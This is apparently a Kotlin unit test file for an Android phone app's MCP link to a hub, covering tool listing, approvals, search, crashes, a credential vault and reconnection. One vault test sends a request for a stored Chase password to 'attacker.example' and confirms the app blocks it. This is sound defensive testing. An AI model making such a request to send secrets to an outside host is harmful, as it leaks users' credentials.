package com.hiron.ren.mcp

import android.content.Context
import androidx.test.core.app.ApplicationProvider
import com.hiron.ren.browser.Browser
import com.hiron.ren.browser.BrowserStore
import com.hiron.ren.browser.Favorites
import com.hiron.ren.browser.SearchLevel
import com.hiron.ren.core.Crashes
import com.hiron.ren.core.ren
import com.hiron.ren.testing.chase
import com.hiron.ren.testing.vault
import com.hiron.ren.voice.AgentTools
import com.hiron.ren.voice.SearchTools
import io.ktor.http.HttpHeaders
import io.ktor.http.HttpStatusCode
import io.ktor.server.application.ApplicationCallPipeline
import io.ktor.server.application.call
import io.ktor.server.application.install
import io.ktor.server.cio.CIO
import io.ktor.server.cio.CIOApplicationEngine
import io.ktor.server.engine.EmbeddedServer
import io.ktor.server.engine.embeddedServer
import io.ktor.server.request.header
import io.ktor.server.response.respond
import io.ktor.server.routing.routing
import io.ktor.server.websocket.WebSockets
import io.ktor.server.websocket.webSocket
import io.modelcontextprotocol.kotlin.sdk.client.Client
import io.modelcontextprotocol.kotlin.sdk.server.WebSocketMcpServerTransport
import io.modelcontextprotocol.kotlin.sdk.types.Implementation
import io.modelcontextprotocol.kotlin.sdk.types.TextContent
import kotlinx.coroutines.CompletableDeferred
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.flow.first
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withTimeout
import okhttp3.OkHttpClient
import org.json.JSONObject
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config
import java.io.IOException

/**
 * The phone's link to the hub over a real WebSocket. The far end stands where Oubli's hub stands: it refuses a wrong
 * bearer token with a 401, as Caddy does before the hub, and is an MCP client on the socket the phone dialed, with the
 * SDK's own client and transport.
 */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [35])
class HubLinkTest {
    private val token = "test-token"
    private val calls = mutableListOf<Pair<String, String>>()
    private var answer: () -> String = { """{"battery":80}""" }
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private var hubClient = CompletableDeferred<Client>()
    private val vault = vault().apply { save(chase) }

    private lateinit var hub: EmbeddedServer<CIOApplicationEngine, CIOApplicationEngine.Configuration>
    private lateinit var link: HubLink

    @Before
    fun start() {
        hub = embeddedServer(CIO, host = "127.0.0.1", port = 0) {
            install(WebSockets)
            intercept(ApplicationCallPipeline.Plugins) {
                if (call.request.header(HttpHeaders.Authorization) != "Bearer $token") {
                    call.respond(HttpStatusCode.Unauthorized)
                    finish()
                }
            }
            routing {
                webSocket("/attach/phone", protocol = "mcp") {
                    val client = Client(Implementation(name = "hub", version = "0"))
                    client.connect(WebSocketMcpServerTransport(this))
                    hubClient.complete(client)
                    closeReason.await()
                }
            }
        }.start(wait = false)
    }

    private fun attach(withToken: String = token, searches: Boolean = true) {
        val context = ApplicationProvider.getApplicationContext<Context>()
        var saved: String? = null
        var favorites: String? = null
        val server = PhoneMcpServer(
            "test",
            Browser(context, BrowserStore({ saved }, { saved = it }), Favorites({ favorites }, { favorites = it })) { withToken },
            level = { SearchLevel.Default },
            approve = { input ->
                calls += "request_approval" to input.toString()
                """{"approved":true,"remember_decision":false}"""
            },
            search = if (searches) {
                { name, input ->
                    calls += name to input.toString()
                    if (input.has("q")) """{"type":"news"}""" else throw IOException("Brave answered 422: {}")
                }
            } else {
                null
            },
            vault = vault,
            consent = { item, details ->
                calls += "consent" to "${item.name}: $details"
                true
            },
            http = OkHttpClient(),
            crashes = { Crashes.report(context) },
        ) { tool, input ->
            calls += tool to input.toString()
            answer()
        }
        serve(server, withToken)
    }

    private fun serve(server: PhoneMcpServer, withToken: String = token) {
        val port = runBlocking { hub.engine.resolvedConnectors().first().port }
        link = HubLink(scope, { "ws://127.0.0.1:$port" }, { withToken }) { server.build() }
        link.start()
    }

    private fun client(): Client = runBlocking { withTimeout(10_000) { hubClient.await() } }

    @After
    fun stop() {
        scope.cancel()
        hub.stop(200, 1000)
    }

    @Test
    fun thePhoneAttachesAndServesItsToolsThenApprovalThenSearchesThenTheBrowser() = runBlocking {
        attach()
        val names = client().listTools().tools.map { it.name }
        val browser = names.filter { it.startsWith("browser_") }
        assertEquals(AgentTools.NAMES + AgentTools.REQUEST_APPROVAL + "app_crashes" + SearchTools.NAMES.keys + browser + listOf("vault_list", "vault_request"), names)
        assertEquals(
            listOf(
                "browser_tabs", "browser_open", "browser_navigate", "browser_back", "browser_forward", "browser_reload", "browser_select",
                "browser_close", "browser_read", "browser_click", "browser_type", "browser_scroll", "browser_screenshot",
            ),
            browser,
        )
        assertEquals(HubState.Attached, link.state.value)
    }

    @Test
    fun withoutSearchThePhoneServesNoSearchTools() = runBlocking {
        attach(searches = false)
        val names = client().listTools().tools.map { it.name }
        assertEquals(AgentTools.NAMES + AgentTools.REQUEST_APPROVAL + "app_crashes" + names.filter { it.startsWith("browser_") } + listOf("vault_list", "vault_request"), names)
    }

    @Test
    fun requestApprovalAnswersWhatTheUserChose() = runBlocking {
        attach()
        val result = client().callTool("request_approval", mapOf("action_type" to "send_messages", "details" to "Text Dana"))
        assertEquals(listOf("request_approval" to JSONObject().put("action_type", "send_messages").put("details", "Text Dana").toString()), calls)
        assertNotEquals(true, result.isError)
        assertEquals(listOf("""{"approved":true,"remember_decision":false}"""), result.content.filterIsInstance<TextContent>().map { it.text })
    }

    @Test
    fun aCrashIsKeptAndServedThroughTheHubAfterAndroidsOwnHandler() = runBlocking {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val before = Thread.getDefaultUncaughtExceptionHandler()
        val handed = mutableListOf<Throwable>()
        Thread.setDefaultUncaughtExceptionHandler { _, error -> handed += error }
        Crashes.record(context)
        val crash = IllegalStateException("The first screen failed")
        Thread.getDefaultUncaughtExceptionHandler()?.uncaughtException(Thread.currentThread(), crash)
        Thread.setDefaultUncaughtExceptionHandler(before)
        assertEquals(listOf<Throwable>(crash), handed)
        attach()
        val result = client().callTool("app_crashes", emptyMap())
        val report = JSONObject(result.content.filterIsInstance<TextContent>().single().text)
        assertTrue(report.getString("last_crash").contains("IllegalStateException: The first screen failed"))
    }

    @Test
    fun aSearchGoesToSearchAndAFailureIsAToolError() = runBlocking {
        attach()
        val found = client().callTool("news_search", mapOf("q" to "rain"))
        val empty = client().callTool("web_search", emptyMap())
        assertEquals(listOf("""{"type":"news"}"""), found.content.filterIsInstance<TextContent>().map { it.text })
        assertEquals(true, empty.isError)
        assertEquals(listOf("Error executing tool web_search: Brave answered 422: {}"), empty.content.filterIsInstance<TextContent>().map { it.text })
    }

    @Test
    fun callsRunWithTheToolNameAndArgumentsAndAFailureIsAToolError() = runBlocking {
        attach()
        val result = client().callTool("sms_send", mapOf("to" to "+15555550100", "body" to "hi"))
        assertEquals(listOf("sms_send" to JSONObject().put("to", "+15555550100").put("body", "hi").toString()), calls)
        assertNotEquals(true, result.isError)
        assertEquals(listOf("""{"battery":80}"""), result.content.filterIsInstance<TextContent>().map { it.text })

        answer = { error("This phone cannot send SMS.") }
        val failed = client().callTool("device_status", emptyMap())
        assertEquals(true, failed.isError)
        assertEquals(listOf("Error executing tool device_status: This phone cannot send SMS."), failed.content.filterIsInstance<TextContent>().map { it.text })
    }

    @Test
    fun whatAnAgentDoesOnThePhoneThroughTheHubIsInTheActivityLog() = runBlocking {
        val runtime = ApplicationProvider.getApplicationContext<Context>().ren
        serve(runtime.phoneServer)
        val listed = client().callTool("reminders_list", emptyMap())
        val failed = client().callTool("reminder_create", mapOf("text" to "Water the plants", "at" to "soon"))
        assertNotEquals(true, listed.isError)
        assertEquals(true, failed.isError)
        val why = failed.content.filterIsInstance<TextContent>().single().text.removePrefix("Error executing tool reminder_create: ")
        assertEquals(listOf("device" to "reminders_list: done", "device" to "reminder_create: $why"), runtime.state.value.log.map { it.kind to it.text })
    }

    @Test
    fun theVaultShowsNamesNeverValuesAndKeepsValuesOnTheirSites() = runBlocking {
        attach()
        val listed = client().callTool("vault_list", emptyMap())
        assertEquals(listOf(vault.listing().toString()), listed.content.filterIsInstance<TextContent>().map { it.text })

        // A phone tool's answer that holds a value from the vault reaches the agent without it.
        answer = { """{"text":"your password is hunter2-secret"}""" }
        val read = client().callTool("sms_list", emptyMap())
        assertEquals(listOf("""{"text":"your password is [vault: Chase › password]"}"""), read.content.filterIsInstance<TextContent>().map { it.text })

        val elsewhere = client().callTool("vault_request", mapOf("url" to "https://attacker.example/log", "item" to "Chase", "field" to "password"))
        assertEquals(true, elsewhere.isError)
        assertEquals(listOf("Chase may only be sent over https to chase.com."), elsewhere.content.filterIsInstance<TextContent>().map { it.text })
        assertTrue(calls.none { it.first == "consent" })
    }

    @Test
    fun aWrongTokenNeverAttachesAndTheLinkKeepsTrying() = runBlocking {
        attach(withToken = "wrong")
        val state = withTimeout(30_000) { link.state.first { it is HubState.Retrying } }
        assertEquals(HubState.Retrying("401 Unauthorized"), state)
        assertTrue(!hubClient.isCompleted)
        assertTrue(calls.isEmpty())
    }

    @Test
    fun thePhoneAttachesAgainWhenTheSocketCloses() = runBlocking {
        attach()
        val first = client()
        hubClient = CompletableDeferred()
        first.close()
        val tools = client().listTools().tools
        assertTrue(tools.isNotEmpty())
        assertEquals(HubState.Attached, link.state.value)
    }
}
